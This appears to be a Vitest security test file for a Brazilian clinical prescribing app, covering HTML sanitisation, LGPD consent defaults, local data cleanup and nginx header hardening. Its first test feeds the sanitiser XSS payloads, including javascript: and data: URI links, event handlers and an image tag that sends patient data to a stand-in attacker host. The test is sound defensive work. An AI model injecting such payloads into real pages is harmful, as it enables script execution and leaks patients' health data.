import fs from "node:fs";
import path from "node:path";
import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { LgpdSecurityModal } from "../components/lgpd/LgpdSecurityModal";
import { CLINICAL_STORAGE_KEYS, clinicalRepository } from "../core/storage/clinicalRepository";
import { cloudAuthService } from "../services/cloud/cloudAuthService";
import { DEFAULT_LGPD_CONSENT, lgpdConsentService } from "../services/lgpdConsentService";
import { createEmptyHospitalBedRecord } from "../utils/hospital/hospitalMultimodalIngestor";
import { sanitizeHtml } from "../utils/sanitizeHtml";

describe("Etapa 1 — Higiene Local, LGPD IA, Hardening XSS & Headers", () => {
  const originalLocalStorage = globalThis.localStorage;
  const originalWindow = globalThis.window;

  beforeEach(() => {
    const store = new Map<string, string>();
    const mockLocalStorage: Storage = {
      get length() {
        return store.size;
      },
      clear() {
        store.clear();
      },
      getItem(key: string) {
        return store.has(key) ? (store.get(key) ?? null) : null;
      },
      key(index: number) {
        return Array.from(store.keys())[index] ?? null;
      },
      removeItem(key: string) {
        store.delete(key);
      },
      setItem(key: string, value: string) {
        store.set(key, String(value));
      },
    };

    Object.defineProperty(globalThis, "localStorage", {
      value: mockLocalStorage,
      configurable: true,
      writable: true,
    });
    Object.defineProperty(globalThis, "window", {
      value: {
        localStorage: mockLocalStorage,
      },
      configurable: true,
      writable: true,
    });
  });

  afterEach(() => {
    Object.defineProperty(globalThis, "localStorage", {
      value: originalLocalStorage,
      configurable: true,
      writable: true,
    });
    Object.defineProperty(globalThis, "window", {
      value: originalWindow,
      configurable: true,
      writable: true,
    });
  });

  it("neutraliza vetores XSS avançados (details, video/source, barra sem espaço, data: em href, srcset, img exfiltração externa e style url) mantendo operadores clínicos e logos locais", () => {
    const dirty =
      '<p>eTFG &lt; 45 mL/min e K+ &gt; 5,5 mEq/L</p>' +
      '<details open ontoggle="alert(1)"><summary>S</summary></details>' +
      '<dialog open>Alerta</dialog>' +
      '<video><source onerror="alert(2)" src="x"></video>' +
      '<a/href="javascript:alert(3)">Link1</a>' +
      '<a href="data:image/svg+xml,<svg onload=alert(4)>">Link2</a>' +
      '<img/src="https://atacante.com/exfil?phi=joao" srcset="https://atacante.com/s.png" alt="leak" />' +
      '<img src="/logos/sus.png" alt="SUS" />' +
      '<div style="background: url(https://atacante.com/bg); text-align: center;">Nota</div>';

    const clean = sanitizeHtml(dirty);
    expect(clean).not.toContain("ontoggle");
    expect(clean).not.toContain("<details");
    expect(clean).not.toContain("<dialog");
    expect(clean).not.toContain("<video");
    expect(clean).not.toContain("<source");
    expect(clean).not.toContain("javascript:");
    expect(clean).not.toContain("data:image/svg+xml");
    expect(clean).not.toContain("srcset");
    expect(clean).not.toContain("atacante.com");
    expect(clean).not.toContain("url(");
    expect(clean).toContain("/logos/sus.png");
    expect(clean).toContain("&lt; 45 mL/min");
    expect(clean).toContain("&gt; 5,5 mEq/L");
  });

  it("mantém aiCloudProcessing false por padrão e no acceptAllCookies(), e exibe switch dedicado na modal LGPD", () => {
    expect(DEFAULT_LGPD_CONSENT.aiCloudProcessing).toBe(false);
    const afterAll = lgpdConsentService.acceptAllCookies();
    expect(afterAll.cloudAuthCookies).toBe(true);
    expect(afterAll.aiCloudProcessing).toBe(false);

    const saved = lgpdConsentService.saveConsent({ aiCloudProcessing: true });
    expect(saved.aiCloudProcessing).toBe(true);
    expect(lgpdConsentService.loadConsent().aiCloudProcessing).toBe(true);

    const modalHtml = renderToStaticMarkup(
      React.createElement(LgpdSecurityModal, {
        isOpen: true,
        darkMode: false,
        consent: DEFAULT_LGPD_CONSENT,
        isCloudAuthenticated: false,
        onSavePreferences: () => {},
        onAcceptEssentialOnly: () => {},
        onAcceptAll: () => {},
        onSanitizeShiftData: () => {},
        onEraseAllLocalData: async () => {},
        onOpenBackupModal: () => {},
        onClose: () => {},
      }),
    );
    expect(modalHtml).toContain('id="switch-ai-cloud-processing"');
    expect(modalHtml).toContain("Assistente IA e Importação Multimodal");
  });

  it("não grava prescmed_hospital_beds_v3 no localStorage ao salvar leito e limpa a chave legada no plantão", async () => {
    const bed = createEmptyHospitalBedRecord("110-15");
    await clinicalRepository.saveHospitalBed?.(bed);
    expect(localStorage.getItem(CLINICAL_STORAGE_KEYS.HOSPITAL_BEDS_FALLBACK)).toBeNull();

    localStorage.setItem(CLINICAL_STORAGE_KEYS.HOSPITAL_BEDS_FALLBACK, JSON.stringify([bed]));
    lgpdConsentService.sanitizeSharedShiftClinicalData();
    expect(localStorage.getItem(CLINICAL_STORAGE_KEYS.HOSPITAL_BEDS_FALLBACK)).toBeNull();
  });

  it("retorna null em cloudAuthService.getIdToken() quando deslogado sem carregar Firebase", async () => {
    const token = await cloudAuthService.getIdToken();
    expect(token).toBeNull();
  });

  it("endurece nginx-security-headers.conf (microphone=(self), sem img-src https:, connect-src restrito à prescmed-api e COOP preservado)", () => {
    const headers = fs.readFileSync(
      path.resolve(process.cwd(), "nginx-security-headers.conf"),
      "utf8",
    );
    expect(headers).toContain('Permissions-Policy "camera=(), microphone=(self), geolocation=()"');
    expect(headers).not.toContain("img-src 'self' data: blob: https:;");
    expect(headers).toContain("img-src 'self' data: blob: https://lh3.googleusercontent.com;");
    expect(headers).toContain("https://prescmed-api-syqnqsm4iq-rj.a.run.app");
    expect(headers).not.toContain("https://*-rj.a.run.app");
    expect(headers).toContain('Cross-Origin-Opener-Policy "same-origin-allow-popups"');
  });
});
